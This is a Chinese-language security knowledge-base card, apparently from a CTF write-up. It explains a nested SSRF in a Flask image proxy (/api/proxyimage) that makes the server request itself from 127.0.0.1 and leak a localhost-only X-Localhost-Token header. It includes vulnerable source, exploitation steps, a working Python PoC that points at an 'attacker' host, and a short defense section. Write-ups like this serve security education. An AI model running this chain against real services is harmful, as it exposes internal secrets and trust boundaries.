---
id: web-generic-ssrf-image-proxy-nested-localhost-header-leak
title: Flask 图片代理 /api/proxyimage SSRF 套娃：内层请求自身打 127.0.0.1 拿只给 localhost 附加的 X-Localhost-Token 响应头
type: scenario
domain: web
path: web/generic/ssrf
technique: image-proxy-nested-ssrf-localhost-header-leak
tags:
- python
- flask
- ssrf
- localhost
- header-leak
- image-proxy
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1381
  verified_at: '2026-12-18T21:59:44+08:00'
  notes: 已对照原文核对：/api/proxyimage 源码（urlparse 无 netloc 补 request.host、Content-Type startswith image/、响应头透传）、after_request 对 remote_addr==127.0.0.1 加 X-Localhost-Token、双层 URL 打 127.0.0.1:8075 与自建服务器返回 image/2333 的 PoC 均与原文一致；卡片未含比赛名/题目名/来源 URL。
url: /docs/web/generic/ssrf/web-generic-ssrf-image-proxy-nested-localhost-header-leak/
draft: false
kb_aliases:
- proxyimage SSRF 套娃
- X-Localhost-Token 响应头
- 图片代理 Content-Type image 校验绕过
- SSRF 打自身 remote_addr 127.0.0.1
---

## 一句话结论

Flask 的 `/api/proxyimage?url=` 用 `requests.get` 抓任意 URL 并原样回传响应头（只要求目标 `Content-Type` 以 `image/` 开头），而 after_request 只在 `request.remote_addr == 127.0.0.1` 时给响应加 `X-Localhost-Token`；把 url 指向 `http://127.0.0.1:<port>/api/proxyimage?url=http://自己的服务器/`，内层请求从 localhost 发出、自建服务器回 `Content-Type: image/2333` 过校验 → 外层把带 X-Localhost-Token 的响应头带回来。

## 原理

- 源码（Flask）：
```python
@app.route("/api/proxyimage", methods=["GET"])
def proxyimage():
    url = request.args.get("url", '')
    parsed = parse.urlparse(url, "http")
    if not parsed.netloc:
        parsed = parsed._replace(netloc=request.host)   # 无 host 时补成当前 host
    url = parsed.geturl()
    resp = requests.get(url)
    if not resp.headers["Content-Type"].startswith("image/"):
        raise Exception("Not a valid image")
    # 除 content-encoding 等外，把响应头原样复制给客户端
    return Response(resp.content, resp.status_code, headers)
```
- after_request 的 `secure()`：对非 jpg/png/gif 结尾的路径加安全头，并 `if request.remote_addr == "127.0.0.1": response.headers["X-Localhost-Token"] = LOCALHOST`（flag 就在此头）。
- 套娃：`/api/proxyimage?url=http://127.0.0.1:8075/api/proxyimage?url=http://attacker/`
  - 外层由攻击者发起（remote_addr 非 127.0.0.1）。
  - 外层 `requests.get` 请求内层 URL → 内层收到的请求 remote_addr == 127.0.0.1 → after_request 把 `X-Localhost-Token` 加进内层响应头。
  - 内层再请求 attacker 的 URL；attacker 服务器返回 `Content-Type: image/2333`（满足 `startswith("image/")`）→ 内层放行。
  - 外层把内层的响应头原样返回 → 客户端在头里读到 X-Localhost-Token。
- 关键在于「SSRF 请求自身让来源变成 127.0.0.1」+「响应头透传」；`parse.urlparse(url, "http")` 的无 netloc 补全还能打相对路径。

## 触发条件

- 存在按 url 参数做请求并回传响应头的代理/抓图接口。
- 有只对 `remote_addr == 127.0.0.1` 才附加的敏感数据（响应头/页面）。
- 目标接口对响应 `Content-Type` 有 `image/` 之类的前缀校验（可用自建服务器伪造）。

## 利用步骤

1. 起一个返回 `Content-Type: image/2333` 的自建 HTTP 服务器。
2. 构造双层 URL：`http://target/api/proxyimage?url=http://127.0.0.1:8075/api/proxyimage?url=http://attacker/`。
3. 请求外层，读响应头里的 `X-Localhost-Token`。

## PoC

```python
import requests
url = "http://target/api/proxyimage?url=http://127.0.0.1:8075/api/proxyimage?url=http://attacker/"
r = requests.get(url)
print(r.headers["X-Localhost-Token"])
```

自建服务器响应：
```http
HTTP/1.1 200 OK
Content-Type: image/2333
```

## 变体与关联

- 同类「SSRF 打本机命中 localhost 信任」：[[web-generic-ssrf-private-ip-check-302-redirect-localhost-trust]]、[[web-generic-ssrf-proxy-api-json-arbitrary-url-localhost-readflag]]。
- 也常见「无 host 的 url 被补成当前 host」的 SSRF 入口（相对路径打本机）。

## 检测与防御

- 图片代理只允许白名单域名/协议，禁打内网与 127.0.0.1，禁用重定向；不要用 `remote_addr == 127.0.0.1` 做权限判定。
- 不要原样透传上游响应头；对 Content-Type 做真实内容（magic）校验。
